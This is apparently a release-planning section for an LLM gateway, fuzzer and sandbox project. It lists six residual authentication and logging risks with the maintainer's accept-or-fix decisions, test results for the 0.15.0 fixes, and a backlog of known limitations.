- The final-body gate patches a LiteLLM internal; it starts only on LiteLLM 1.113.0 and 1.113.0rc1.

## Residual security risks: maintainer decisions (2026-11-28)

Found in the 0.14.1 reviews and left open for a decision. The maintainer reviewed them on 2026-11-28 and approved the recommendation for each: accept 1, 2 and 6, and fix 3, 4 and 5 in 0.15.0 (PR #178, merged as `307b85b`).

| # | Risk | Decision | Reason / fix |
|---|------|----------|--------------|
| 1 | **OIDC revocation cutoff vs IdP clock skew.** An IdP clock ahead of the gateway by less than `leeway_s` lets a token issued just before a revocation survive it. | **Accepted** | The window is shorter than `leeway_s` (at most 300 s, default 60). Closing it would refuse every fresh sign-in for that long after each revocation. |
| 2 | **Any-case revocation with `user_claim: sub`.** Two OIDC subjects differing only in case would both be cut off. | **Accepted** | Over-revocation fails safe, and IdPs do not issue subjects that differ only in case. |
| 3 | **`token offboard`, `token revoke --user` and group revocation compared names exactly.** Fails open: tokens minted under another letter case kept working. | **Fixed for 0.15.0** | All three (and `token enable`) now match the user name in any case; group names stay exact. Tests: `tests/test_release_risk_followups.py`. |
| 4 | **Plain syslog/HTTP SIEM targets accepted the name `localhost`.** | **Fixed for 0.15.0** | Plain `udp://`, `tcp://` and `http://` targets need a loopback IP literal. Configs naming `localhost` must change to `127.0.0.1` (CHANGELOG). |
| 5 | **SAML:** no `Destination` accepted; bearer `SubjectConfirmationData` NotBefore and IdP sign-in age unchecked; replay caches uncapped. | **Partly fixed for 0.15.0, rest accepted** | Fixed: replay entries expire with their request and are capped at 50,000 (refuse when full); SCD `NotBefore` checked; optional `saml.max_authn_age_s` with `ForceAuthn`. Accepted: a response without `Destination`, since the signed assertion's Recipient and `InResponseTo` bind it to this gateway. |
| 6 | **0.14.0 stores after upgrade:** exact-case disables that 0.14.0 wrote for SCIM-deleted users keep matching exactly. | **Accepted with an upgrade note** | Affects only deployments that ran 0.14.0 with SCIM. CHANGELOG and GATEWAY.md tell operators to run `token offboard` once for those users (now any-case). |

Verification of the fixes (2026-11-28, branch `claude/project-thread-3g0z22`, Python 3.13, Linux): `ruff check` and `ruff format --check` clean, `mypy src` clean, `pytest` 2383 passed, 6 skipped. The 15 new tests in `tests/test_release_risk_followups.py` and `tests/test_release_risk_followups_saml.py` were run against the unfixed `src/`: 13 failed (the 2 that passed check paths that must keep working). Not yet run: a fresh-install run and the R20 staging check, which belong to the 0.15.0 release.

## Backlog (not release blockers)

- Gateway: the per-user token budget (`limits.tokens_per_user_per_day`) is in memory per process; there is no money-denominated budget. (Upstream hostname resolution now counts toward the call deadline, and an upstream 429 reaches clients as 429 with a clamped `Retry-After`, per Dusty's decision on 2026-11-24.)
- Fuzzer: response status line and headers are bounded per read only; the Anthropic SDK timeout is per read; a timed-out synchronous `module:callable` target keeps running in a worker thread. (`header=` now takes `env:`/`file:` references, secret files are capped at 64 KiB, and Anthropic refusals score as blocked.)
- Sandbox: the approval timeout (`approval_timeout_s`) is off by default, and a timed-out sync approver keeps running in its thread. (`guard_tool(session=None)` now warns, the audit log writes non-finite floats as strings, and `JsonSchemaValidator` caps input at 1,000,000 characters.)
